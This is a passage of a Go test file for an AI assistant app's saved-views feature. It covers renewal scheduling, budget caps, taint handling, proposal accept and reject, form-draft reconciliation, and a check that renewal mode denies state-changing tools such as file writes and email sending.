package canvas_test

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/csv"
	"encoding/json"
	"errors"
	"fmt"
	"image/png"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/anggasct/aura/internal/modules/canvas"
	"github.com/anggasct/aura/internal/platform/fault"
	"github.com/anggasct/aura/internal/platform/principal"
	dbsqlite "github.com/anggasct/aura/internal/platform/sqlite"
	"github.com/anggasct/aura/internal/platform/sqlite/sqlitetest"
	"github.com/anggasct/aura/internal/platform/storage"
	"github.com/anggasct/aura/internal/platform/tools"
	"github.com/anggasct/aura/internal/platform/turn"
	turnstore "github.com/anggasct/aura/internal/platform/turn/store"
)

type stubViewSchedulePort struct {
	mu             sync.Mutex
	schedules      map[string]*canvas.ViewScheduleInfo
	subdailyCount  int
	failedCost     int64
	pausedViews    []string
	deletedViews   []string
	intervalByWhen func(json.RawMessage) (time.Duration, error)
}

func (p *stubViewSchedulePort) GetViewSchedule(_ context.Context, viewID string) (*canvas.ViewScheduleInfo, error) {
	p.mu.Lock()
	defer p.mu.Unlock()
	if s, ok := p.schedules[viewID]; ok && s != nil {
		cp := *s
		return &cp, nil
	}
	return &canvas.ViewScheduleInfo{}, nil
}

func (p *stubViewSchedulePort) UpsertViewSchedule(_ context.Context, view *canvas.SavedViewRecord, whenJSON json.RawMessage) (*canvas.ViewScheduleInfo, error) {
	p.mu.Lock()
	defer p.mu.Unlock()
	if p.schedules == nil {
		p.schedules = make(map[string]*canvas.ViewScheduleInfo)
	}
	interval := 24 * time.Hour
	if d, err := p.EstimateWhenInterval(whenJSON); err == nil && d > 0 {
		interval = d
	}
	info := &canvas.ViewScheduleInfo{
		JobID:           "job_" + view.ID,
		Enabled:         true,
		State:           "active",
		When:            whenJSON,
		IntervalSeconds: int64(interval.Seconds()),
	}
	p.schedules[view.ID] = info
	cp := *info
	return &cp, nil
}

func (p *stubViewSchedulePort) PauseViewSchedule(_ context.Context, viewID string) error {
	p.mu.Lock()
	defer p.mu.Unlock()
	p.pausedViews = append(p.pausedViews, viewID)
	if s, ok := p.schedules[viewID]; ok && s != nil {
		s.Enabled = false
		s.State = "paused"
	}
	return nil
}

func (p *stubViewSchedulePort) DeleteViewScheduleTx(_ context.Context, viewID string) error {
	p.mu.Lock()
	defer p.mu.Unlock()
	p.deletedViews = append(p.deletedViews, viewID)
	delete(p.schedules, viewID)
	return nil
}

func (p *stubViewSchedulePort) CountActiveSubdailyViews(_ context.Context, _ string) (int, error) {
	p.mu.Lock()
	defer p.mu.Unlock()
	return p.subdailyCount, nil
}

func (p *stubViewSchedulePort) EstimateWhenInterval(whenJSON json.RawMessage) (time.Duration, error) {
	if p.intervalByWhen != nil {
		return p.intervalByWhen(whenJSON)
	}
	var w struct {
		Kind         string `json:"kind"`
		EveryMinutes int    `json:"every_minutes"`
	}
	if err := json.Unmarshal(whenJSON, &w); err != nil {
		return 0, err
	}
	switch w.Kind {
	case "interval":
		if w.EveryMinutes > 0 {
			return time.Duration(w.EveryMinutes) * time.Minute, nil
		}
		return time.Hour, nil
	case "weekly":
		return 7 * 24 * time.Hour, nil
	default:
		return 24 * time.Hour, nil
	}
}

func (p *stubViewSchedulePort) ConfirmViewSchedule(_ context.Context, _ string) error { return nil }

func (p *stubViewSchedulePort) ResumeViewSchedule(_ context.Context, _ string) error { return nil }

type stubViewNotifier struct {
	mu     sync.Mutex
	events []string
}

func (n *stubViewNotifier) NotifyViewEvent(_ context.Context, _, viewID, kind, _, msg string) {
	n.mu.Lock()
	defer n.mu.Unlock()
	n.events = append(n.events, fmt.Sprintf("%s:%s:%s", viewID, kind, msg))
}

func (n *stubViewNotifier) list() []string {
	n.mu.Lock()
	defer n.mu.Unlock()
	out := make([]string, len(n.events))
	copy(out, n.events)
	return out
}

type stubRenewalExec struct {
	fn func(ctx context.Context, req *canvas.ViewRenewalTurnRequest) (canvas.ViewRenewalTurnResult, error)
}

func (e *stubRenewalExec) RunViewRenewalTurn(ctx context.Context, req *canvas.ViewRenewalTurnRequest) (canvas.ViewRenewalTurnResult, error) {
	return e.fn(ctx, req)
}

type stubReadOnlyChecker struct {
	verified map[string]bool
}

func (c *stubReadOnlyChecker) IsAppReadOnlyVerified(_ context.Context, appID string, _ []string) (verified bool, appName string) {
	return c.verified[appID], appID
}

type stubMonthlyBudget struct {
	micros int64
}

func (b *stubMonthlyBudget) OwnerMonthlyBudgetMicros(_ context.Context) int64 {
	return b.micros
}

type stubViewTurns struct {
	mu   sync.Mutex
	reqs []*canvas.PromptTurnRequest
}

func (s *stubViewTurns) SubmitPrompt(_ context.Context, req *canvas.PromptTurnRequest) (string, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	cp := *req
	s.reqs = append(s.reqs, &cp)
	if req.SessionID != "" {
		return req.SessionID, nil
	}
	return "app/main/new_session", nil
}

type stubViewBroadcaster struct {
	mu     sync.Mutex
	frames []turn.HubFrame
}

func (b *stubViewBroadcaster) Publish(_ string, frame *turn.HubFrame) turn.HubFrame {
	b.mu.Lock()
	defer b.mu.Unlock()
	if frame != nil {
		b.frames = append(b.frames, *frame)
		return *frame
	}
	return turn.HubFrame{}
}

func openSavedViewTestDB(t *testing.T) (*sql.DB, *turnstore.TurnStore) {
	t.Helper()
	dbPath := filepath.Join(t.TempDir(), "saved-views.db")
	sqlitetest.Seed(t, dbPath, turnstore.Schema(), storage.Schema(), canvas.Schema())
	db, err := dbsqlite.Open(t.Context(), dbPath, dbsqlite.Options{})
	if err != nil {
		t.Fatalf("open db: %v", err)
	}
	t.Cleanup(func() { _ = db.Close() })
	return db, turnstore.NewTurnStore(db)
}

func insertTestSession(t *testing.T, db *sql.DB, sessionID, ownerID string) {
	t.Helper()
	now := time.Now().UTC().Format(time.RFC3339Nano)
	if _, err := db.ExecContext(t.Context(), `INSERT INTO session (id, owner_id, agent_id, origin, metadata_json, created_at, updated_at) VALUES (?, ?, 'main', 'app', '{}', ?, ?)`, sessionID, ownerID, now, now); err != nil {
		t.Fatalf("insert session: %v", err)
	}
}

func TestSavedViewSurvivesChatDelete(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, ts := openSavedViewTestDB(t)
	insertTestSession(t, db, "app/main/chat1", principal.OwnerID)

	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	ts.RegisterSessionDeleteHook(func(hCtx context.Context, ownerID string, ids []string) error {
		return store.DeleteBySessionIDsTx(hCtx, ownerID, ids)
	})
	svc, err := canvas.NewService(&canvas.ServiceDeps{Store: store})
	if err != nil {
		t.Fatal(err)
	}

	panel, err := svc.Present(ctx, &canvas.PresentInput{
		OwnerID:   principal.OwnerID,
		SessionID: "app/main/chat1",
		Title:     "Spending",
		Components: []canvas.Component{
			{Type: canvas.ComponentText, Markdown: "Groceries: 400"},
		},
	})
	if err != nil {
		t.Fatalf("Present: %v", err)
	}
	kept, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Monthly Spending",
		PanelID:   panel.ID,
		SessionID: "app/main/chat1",
	})
	if err != nil {
		t.Fatalf("KeepView: %v", err)
	}

	if _, err := ts.DeleteOwnerSession(ctx, &turnstore.DeleteSessionRequest{
		OwnerID:   principal.OwnerID,
		SessionID: "app/main/chat1",
	}); err != nil {
		t.Fatalf("DeleteOwnerSession: %v", err)
	}

	panels, err := svc.List(ctx, canvas.ListFilter{OwnerID: principal.OwnerID, IncludeDismissed: true})
	if err != nil {
		t.Fatalf("List panels: %v", err)
	}
	if len(panels) != 0 {
		t.Fatalf("expected ephemeral panel deleted with chat, got %d", len(panels))
	}

	got, err := svc.GetView(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatalf("GetView after chat delete: %v", err)
	}
	if got.View.OriginSessionID != "" {
		t.Fatalf("origin_session_id = %q, want empty (NULL after chat delete)", got.View.OriginSessionID)
	}
	if len(got.Blueprint) == 0 {
		t.Fatalf("expected saved view blueprint preserved after chat delete")
	}
}

func TestSavedViewNoAutonomousMutation(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	insertTestSession(t, db, "app/main/chat2", principal.OwnerID)

	bc := &stubViewBroadcaster{}
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	svc, err := canvas.NewService(&canvas.ServiceDeps{Store: store, Broadcaster: bc})
	if err != nil {
		t.Fatal(err)
	}
	panel, err := svc.Present(ctx, &canvas.PresentInput{
		OwnerID:    principal.OwnerID,
		SessionID:  "app/main/chat2",
		Title:      "Weekly Report",
		Components: []canvas.Component{{Type: canvas.ComponentText, Markdown: "OK"}},
	})
	if err != nil {
		t.Fatal(err)
	}

	if _, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:        principal.OwnerID,
		PanelID:        panel.ID,
		AutonomousKeep: true,
	}); !fault.HasCode(err, canvas.ErrorCodeForbidden) {
		t.Fatalf("autonomous keep err = %v, want canvas_forbidden", err)
	}

	res1, err := svc.ProposeKeep(ctx, principal.OwnerID, panel.ID, "Weekly Report", "Useful summary")
	if err != nil {
		t.Fatalf("ProposeKeep 1: %v", err)
	}
	if res1["proposed"] != true {
		t.Fatalf("first propose-keep = %v, want proposed=true", res1)
	}
	res2, err := svc.ProposeKeep(ctx, principal.OwnerID, panel.ID, "Weekly Report", "Again")
	if err != nil {
		t.Fatalf("ProposeKeep 2: %v", err)
	}
	if res2["proposed"] != false {
		t.Fatalf("second propose-keep = %v, want proposed=false (at most once per panel)", res2)
	}

	views, _, _, err := svc.ListViews(ctx, canvas.SavedViewListFilter{OwnerID: principal.OwnerID})
	if err != nil {
		t.Fatal(err)
	}
	if len(views) != 0 {
		t.Fatalf("propose-keep mutated saved_view rows: got %d", len(views))
	}

	if _, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:          principal.OwnerID,
		PanelID:          panel.ID,
		AutonomousKeep:   true,
		AutomationKeepOK: true,
	}); err != nil {
		t.Fatalf("automation-approved keep failed: %v", err)
	}
}

func TestSavedViewRenewalDataOnlyCommits(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	svc, err := canvas.NewService(&canvas.ServiceDeps{Store: store})
	if err != nil {
		t.Fatal(err)
	}

	bp1 := json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"table","id":"tbl1","headers":["Category","Amount"],"rows":[["Food","100"]]}}`)
	kept, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Spending",
		Blueprint: bp1,
	})
	if err != nil {
		t.Fatal(err)
	}

	for i := 2; i <= 12; i++ {
		run, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID)
		if err != nil {
			t.Fatalf("TriggerManualRenewal #%d: %v", i, err)
		}
		updatedBP := json.RawMessage(fmt.Sprintf(`{"schema_version":"a2ui.v1","root":{"type":"table","id":"tbl1","headers":["Category","Amount"],"rows":[["Food","%d"]]}}`, i*100))
		commitRes, err := svc.CommitRefresh(ctx, &canvas.CommitRefreshInput{
			SessionID: canvas.RenewalSessionID(kept.View.ID, run.OccurrenceID),
			OwnerID:   principal.OwnerID,
			ViewID:    kept.View.ID,
			Blueprint: updatedBP,
			Summary:   fmt.Sprintf("Refresh %d", i),
		})
		if err != nil {
			t.Fatalf("CommitRefresh #%d: %v", i, err)
		}
		if !commitRes.Committed || commitRes.HasPendingProposal || commitRes.CurrentVersion != int64(i) {
			t.Fatalf("CommitRefresh #%d = %+v, want committed version %d", i, commitRes, i)
		}
	}

	versions, err := svc.ListViewVersions(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if len(versions) != 10 {
		t.Fatalf("version history count = %d, want 10 (oldest pruned)", len(versions))
	}
	if versions[0].Version != 12 || versions[len(versions)-1].Version != 3 {
		t.Fatalf("version range = %d..%d, want 12..3", versions[0].Version, versions[len(versions)-1].Version)
	}
}

func TestSavedViewRenewalStructuralDiffCreatesProposal(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	svc, err := canvas.NewService(&canvas.ServiceDeps{Store: store})
	if err != nil {
		t.Fatal(err)
	}

	bp1 := json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"table","id":"tbl1","headers":["Category","Amount"],"rows":[["Food","100"]]}}`)
	kept, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Spending",
		Blueprint: bp1,
	})
	if err != nil {
		t.Fatal(err)
	}
	run1, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}

	bpWithNewCol := json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"table","id":"tbl1","headers":["Category","Amount","Notes"],"rows":[["Food","120","Dinner"]]}}`)
	res, err := svc.CommitRefresh(ctx, &canvas.CommitRefreshInput{
		SessionID: canvas.RenewalSessionID(kept.View.ID, run1.OccurrenceID),
		OwnerID:   principal.OwnerID,
		ViewID:    kept.View.ID,
		Blueprint: bpWithNewCol,
		Summary:   "Added Notes column",
	})
	if err != nil {
		t.Fatalf("CommitRefresh structural diff: %v", err)
	}
	if res.Committed || !res.HasPendingProposal || res.CurrentVersion != 1 {
		t.Fatalf("structural diff res = %+v, want pending proposal on version 1", res)
	}

	detail, err := svc.GetView(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if detail.PendingProposal == nil || !detail.View.HasPendingProposal {
		t.Fatalf("expected pending proposal stored")
	}

	rejected, err := svc.RejectProposal(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if rejected.View.CurrentVersion != 1 || rejected.View.HasPendingProposal {
		t.Fatalf("after reject: version=%d has_proposal=%t", rejected.View.CurrentVersion, rejected.View.HasPendingProposal)
	}

	run2, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.CommitRefresh(ctx, &canvas.CommitRefreshInput{
		SessionID: canvas.RenewalSessionID(kept.View.ID, run2.OccurrenceID),
		OwnerID:   principal.OwnerID,
		ViewID:    kept.View.ID,
		Blueprint: bpWithNewCol,
		Summary:   "Added Notes column",
	}); err != nil {
		t.Fatal(err)
	}
	accepted, err := svc.AcceptProposal(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if accepted.View.CurrentVersion != 2 || accepted.View.HasPendingProposal {
		t.Fatalf("after accept: version=%d has_proposal=%t", accepted.View.CurrentVersion, accepted.View.HasPendingProposal)
	}
}

func TestSavedViewFailureThresholdsAndRecovery(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	sched := &stubViewSchedulePort{}
	notifier := &stubViewNotifier{}
	shouldFail := true
	var svc *canvas.Service
	exec := &stubRenewalExec{
		fn: func(runCtx context.Context, req *canvas.ViewRenewalTurnRequest) (canvas.ViewRenewalTurnResult, error) {
			if shouldFail {
				return canvas.ViewRenewalTurnResult{Succeeded: false, SafeErrorCode: "auth_expired", ErrorMessage: "Gmail signed out"}, nil
			}
			if _, err := svc.CommitRefresh(runCtx, &canvas.CommitRefreshInput{SessionID: canvas.RenewalSessionID(req.ViewID, req.OccurrenceID), OwnerID: req.OwnerID, ViewID: req.ViewID, Unchanged: true}); err != nil {
				return canvas.ViewRenewalTurnResult{}, err
			}
			return canvas.ViewRenewalTurnResult{Succeeded: true}, nil
		},
	}
	svc, err = canvas.NewService(&canvas.ServiceDeps{
		Store:       store,
		Schedules:   sched,
		RenewalExec: exec,
		Notifier:    notifier,
	})
	if err != nil {
		t.Fatal(err)
	}

	dailyView, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Daily Money",
		Blueprint: json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"text","text":"100"}}`),
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ConfigureViewSchedule(ctx, principal.OwnerID, dailyView.View.ID, &canvas.ConfigureViewScheduleInput{
		Enabled: true,
		When:    json.RawMessage(`{"kind":"daily","times":["07:00"]}`),
	}); err != nil {
		t.Fatal(err)
	}

	if _, _, err := svc.RunScheduledViewRenewal(ctx, dailyView.View.ID, "occ_d1"); err == nil {
		t.Fatalf("expected daily failure")
	}
	events := notifier.list()
	if len(events) != 1 || !strings.Contains(events[0], "view_renewal_failed") {
		t.Fatalf("daily 1st failure notifications = %v, want 1 failure notification", events)
	}

	shouldFail = false
	if _, _, err := svc.RunScheduledViewRenewal(ctx, dailyView.View.ID, "occ_d2"); err != nil {
		t.Fatalf("daily recovery failed: %v", err)
	}
	events = notifier.list()
	if len(events) != 2 || !strings.Contains(events[1], "Works again") {
		t.Fatalf("after recovery notifications = %v, want Works again", events)
	}

	hourlyView, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Hourly Feed",
		Blueprint: json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"text","text":"ok"}}`),
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ConfigureViewSchedule(ctx, principal.OwnerID, hourlyView.View.ID, &canvas.ConfigureViewScheduleInput{
		Enabled:         true,
		When:            json.RawMessage(`{"kind":"interval","every_minutes":60}`),
		ConfirmHighCost: true,
	}); err != nil {
		t.Fatal(err)
	}

	shouldFail = true
	for i := 1; i <= 2; i++ {
		_, _, _ = svc.RunScheduledViewRenewal(ctx, hourlyView.View.ID, fmt.Sprintf("occ_h%d", i))
	}
	if len(notifier.list()) != 2 {
		t.Fatalf("hourly failures 1..2 should not notify yet, got %v", notifier.list())
	}
	_, _, _ = svc.RunScheduledViewRenewal(ctx, hourlyView.View.ID, "occ_h3")
	if len(notifier.list()) != 3 || !strings.Contains(notifier.list()[2], "view_renewal_paused") {
		t.Fatalf("hourly 3rd failure notifications = %v, want view_renewal_paused", notifier.list())
	}
	if len(sched.pausedViews) == 0 || sched.pausedViews[len(sched.pausedViews)-1] != hourlyView.View.ID {
		t.Fatalf("hourly 3rd failure should auto-pause schedule, paused=%v", sched.pausedViews)
	}
}

func TestSavedViewBudgetPauseAndSubdailyCap(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	sched := &stubViewSchedulePort{subdailyCount: 5}
	notifier := &stubViewNotifier{}
	svc, err := canvas.NewService(&canvas.ServiceDeps{
		Store:         store,
		Schedules:     sched,
		Notifier:      notifier,
		MonthlyBudget: &stubMonthlyBudget{micros: 10000000},
	})
	if err != nil {
		t.Fatal(err)
	}

	kept, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Budgeted",
		Blueprint: json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"text","text":"v1"}}`),
	})
	if err != nil {
		t.Fatal(err)
	}

	if _, err := svc.ConfigureViewSchedule(ctx, principal.OwnerID, kept.View.ID, &canvas.ConfigureViewScheduleInput{
		Enabled:         true,
		When:            json.RawMessage(`{"kind":"interval","every_minutes":60}`),
		ConfirmHighCost: true,
	}); !fault.HasCode(err, canvas.ErrorCodeSubdailyLimitReached) {
		t.Fatalf("6th subdaily schedule err = %v, want subdaily_view_limit_reached", err)
	}

	sched.subdailyCount = 0
	if _, err := svc.ConfigureViewSchedule(ctx, principal.OwnerID, kept.View.ID, &canvas.ConfigureViewScheduleInput{
		Enabled:         true,
		When:            json.RawMessage(`{"kind":"interval","every_minutes":60}`),
		ConfirmHighCost: false,
	}); !fault.HasCode(err, canvas.ErrorCodeHighCostConfirmReq) {
		t.Fatalf("high cost without confirm err = %v, want high_cost_confirmation_required", err)
	}

	run3, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.CommitRefresh(ctx, &canvas.CommitRefreshInput{
		SessionID: canvas.RenewalSessionID(kept.View.ID, run3.OccurrenceID),
		OwnerID:   principal.OwnerID,
		ViewID:    kept.View.ID,
		Blueprint: json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"text","text":"v2"}}`),
	}); err != nil {
		t.Fatal(err)
	}
	if err := store.RecordRenewalCost(ctx, kept.View.ID, run3.OccurrenceID, 2000000, time.Now().UTC()); err != nil {
		t.Fatal(err)
	}

	if _, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID); !fault.HasCode(err, canvas.ErrorCodeViewPausedBudget) {
		t.Fatalf("renewal over monthly budget err = %v, want view_paused_budget", err)
	}
	detail, err := svc.GetView(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if detail.View.State != canvas.SavedViewStatePausedBudget {
		t.Fatalf("state = %q, want paused_budget", detail.View.State)
	}
}

func TestSavedViewOverlapAndBootReconcile(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	svc, err := canvas.NewService(&canvas.ServiceDeps{Store: store})
	if err != nil {
		t.Fatal(err)
	}

	kept, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Overlap Test",
		Blueprint: json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"text","text":"v1"}}`),
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID); !fault.HasCode(err, canvas.ErrorCodeViewUpdating) {
		t.Fatalf("concurrent manual renewal err = %v, want view_updating", err)
	}

	if err := svc.ReconcileOnBoot(ctx); err != nil {
		t.Fatalf("ReconcileOnBoot: %v", err)
	}
	afterBoot, err := svc.GetView(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if afterBoot.View.State != canvas.SavedViewStateActive || afterBoot.View.LastErrorCode != "server_restarted" {
		t.Fatalf("after boot reconcile: state=%q last_error_code=%q", afterBoot.View.State, afterBoot.View.LastErrorCode)
	}
}

func TestSavedViewTaintPropagationAndNeedsCheck(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	svc, err := canvas.NewService(&canvas.ServiceDeps{
		Store:       store,
		AppReadOnly: &stubReadOnlyChecker{verified: map[string]bool{"gmail": false}},
	})
	if err != nil {
		t.Fatal(err)
	}

	kept, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:     principal.OwnerID,
		Title:       "External Email Summary",
		Blueprint:   json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"text","text":"From email"}}`),
		Tainted:     true,
		TaintSource: "gmail message",
		AppIDs:      []string{"gmail"},
		PinnedTools: []string{"plugin_gmail_list"},
	})
	if err != nil {
		t.Fatal(err)
	}
	if kept.View.State != canvas.SavedViewStateNeedsCheck || !kept.View.Tainted {
		t.Fatalf("tainted view = state:%q tainted:%t, want needs_check + tainted=true", kept.View.State, kept.View.Tainted)
	}
	if _, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID); !fault.HasCode(err, canvas.ErrorCodeViewNeedsCheck) {
		t.Fatalf("renew while needs_check err = %v, want view_needs_check", err)
	}

	if _, err := svc.ConfigureViewSchedule(ctx, principal.OwnerID, kept.View.ID, &canvas.ConfigureViewScheduleInput{
		Enabled: true,
		When:    json.RawMessage(`{"kind":"daily","times":["07:00"]}`),
	}); !fault.HasCode(err, canvas.ErrorCodeAppReadOnlyUnverified) {
		t.Fatalf("unverified app schedule err = %v, want app_readonly_unverified", err)
	}

	confirmed, err := svc.ConfirmView(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	if confirmed.State != canvas.SavedViewStateActive || !confirmed.Tainted {
		t.Fatalf("confirmed view = state:%q tainted:%t, want active + tainted preserved", confirmed.State, confirmed.Tainted)
	}

	cat := canvas.ViewsCatalog()
	var getDescResultTaint func(json.RawMessage) bool
	for _, d := range cat.Descriptors {
		if d.ID == "views.get" {
			getDescResultTaint = d.ResultTaint
		}
	}
	if getDescResultTaint == nil || !getDescResultTaint(json.RawMessage(`{"tainted":true}`)) {
		t.Fatalf("views.get ResultTaint must propagate taint when view is tainted")
	}
}

func TestSavedViewRenewalPromptInjectionBlocked(t *testing.T) {
	t.Parallel()
	if allowed, _ := tools.LookAllowed(&tools.Definition{Name: "aura_views_commit_refresh", Risk: tools.RiskChange, StateChanging: true}, false); !allowed {
		t.Fatalf("aura_views_commit_refresh must be allowed inside look renewal mode")
	}
	for _, forbidden := range []*tools.Definition{
		{Name: "write_file", Risk: tools.RiskChange, StateChanging: true},
		{Name: "email_send", Risk: tools.RiskChange, Effectful: true, ExternalSink: true},
		{Name: "aura_purchases_create", Risk: tools.RiskChange, RequiresApproval: true},
		{Name: "plugin_gmail_send", Server: "gmail", Risk: tools.RiskChange},
	} {
		if allowed, _ := tools.LookAllowed(forbidden, false); allowed {
			t.Fatalf("LookAllowed(%s) = true, want false", forbidden.Name)
		}
	}
}

func TestSavedViewFormDraftSyncAndReconcile(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	db, _ := openSavedViewTestDB(t)
	bc := &stubViewBroadcaster{}
	turns := &stubViewTurns{}
	store, err := canvas.NewSQLiteStore(db)
	if err != nil {
		t.Fatal(err)
	}
	svc, err := canvas.NewService(&canvas.ServiceDeps{Store: store, Broadcaster: bc, Turns: turns})
	if err != nil {
		t.Fatal(err)
	}

	bpV1 := json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"form","action_id":"rsvp","title":"Guest List","submit_label":"Send","callback_schema":{"type":"object"},"children":[` +
		`{"type":"input","name":"guest","label":"Guest","input_kind":"text"},` +
		`{"type":"input","name":"count","label":"Count","input_kind":"number","min":1,"max":10},` +
		`{"type":"input","name":"meal","label":"Meal","input_kind":"select","options":[{"value":"veg","label":"Veg"},{"value":"fish","label":"Fish"}]},` +
		`{"type":"input","name":"old_note","label":"Old Note","input_kind":"text"}` +
		`]}}`)
	kept, err := svc.KeepView(ctx, &canvas.KeepSavedViewInput{
		OwnerID:   principal.OwnerID,
		Title:     "Guest Form",
		Blueprint: bpV1,
	})
	if err != nil {
		t.Fatal(err)
	}

	draftVals := json.RawMessage(`{"guest":"Adi","count":9,"meal":"fish","old_note":"late"}`)
	if _, err := svc.SaveFormDraft(ctx, principal.OwnerID, kept.View.ID, "rsvp", 1, draftVals); err != nil {
		t.Fatalf("SaveFormDraft: %v", err)
	}
	sawDraftBroadcast := false
	for _, f := range bc.frames {
		if f.Type == canvas.FrameTypeViewDraft {
			sawDraftBroadcast = true
		}
	}
	if !sawDraftBroadcast {
		t.Fatalf("expected view.draft websocket broadcast")
	}

	run5, err := svc.TriggerManualRenewal(ctx, principal.OwnerID, kept.View.ID)
	if err != nil {
		t.Fatal(err)
	}
	bpV2 := json.RawMessage(`{"schema_version":"a2ui.v1","root":{"type":"form","action_id":"rsvp","title":"Guest List","submit_label":"Send","callback_schema":{"type":"object"},"children":[` +
		`{"type":"input","name":"guest","label":"Guest","input_kind":"text"},` +
		`{"type":"input","name":"count","label":"Count","input_kind":"number","min":1,"max":5},` +
		`{"type":"input","name":"meal","label":"Meal","input_kind":"select","options":[{"value":"veg","label":"Veg"},{"value":"pasta","label":"Pasta"}]}` +
		`]}}`)
	if _, err := svc.CommitRefresh(ctx, &canvas.CommitRefreshInput{
		SessionID: canvas.RenewalSessionID(kept.View.ID, run5.OccurrenceID),
		OwnerID:   principal.OwnerID,
		ViewID:    kept.View.ID,
		Blueprint: bpV2,
	}); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.AcceptProposal(ctx, principal.OwnerID, kept.View.ID); err != nil {
		t.Fatal(err)
	}

	_, err = svc.SubmitViewAction(ctx, principal.OwnerID, kept.View.ID, &canvas.SubmitViewActionInput{
		Version:  1,
		ActionID: "rsvp",
		Payload:  draftVals,
	})
	if !fault.HasCode(err, canvas.ErrorCodeNewerVersion) {
		t.Fatalf("stale submit err = %v, want newer_version", err)
	}
	var conflict *canvas.NewerVersionConflict
	if !errors.As(err, &conflict) {
		t.Fatalf("expected *NewerVersionConflict in error chain, got %T", err)
	}
	if conflict.CurrentVersion != 2 {
		t.Fatalf("conflict.CurrentVersion = %d, want 2", conflict.CurrentVersion)
	}
	if conflict.ReconciledValues["guest"] != "Adi" {
		t.Fatalf("reconciled guest = %v, want Adi", conflict.ReconciledValues["guest"])
	}
	if _, ok := conflict.ReconciledValues["count"]; ok {
		t.Fatalf("out-of-range count=9 must not be silently coerced into reconciled_values")
	}
	if _, ok := conflict.ReconciledValues["meal"]; ok {
		t.Fatalf("removed select option meal=fish must be dropped")
	}
	if len(conflict.DroppedFields) != 3 {
		t.Fatalf("dropped_fields = %+v, want 3 (count, meal, old_note)", conflict.DroppedFields)
	}
}

func TestSavedViewForbidsOperationID(t *testing.T) {
	t.Parallel()
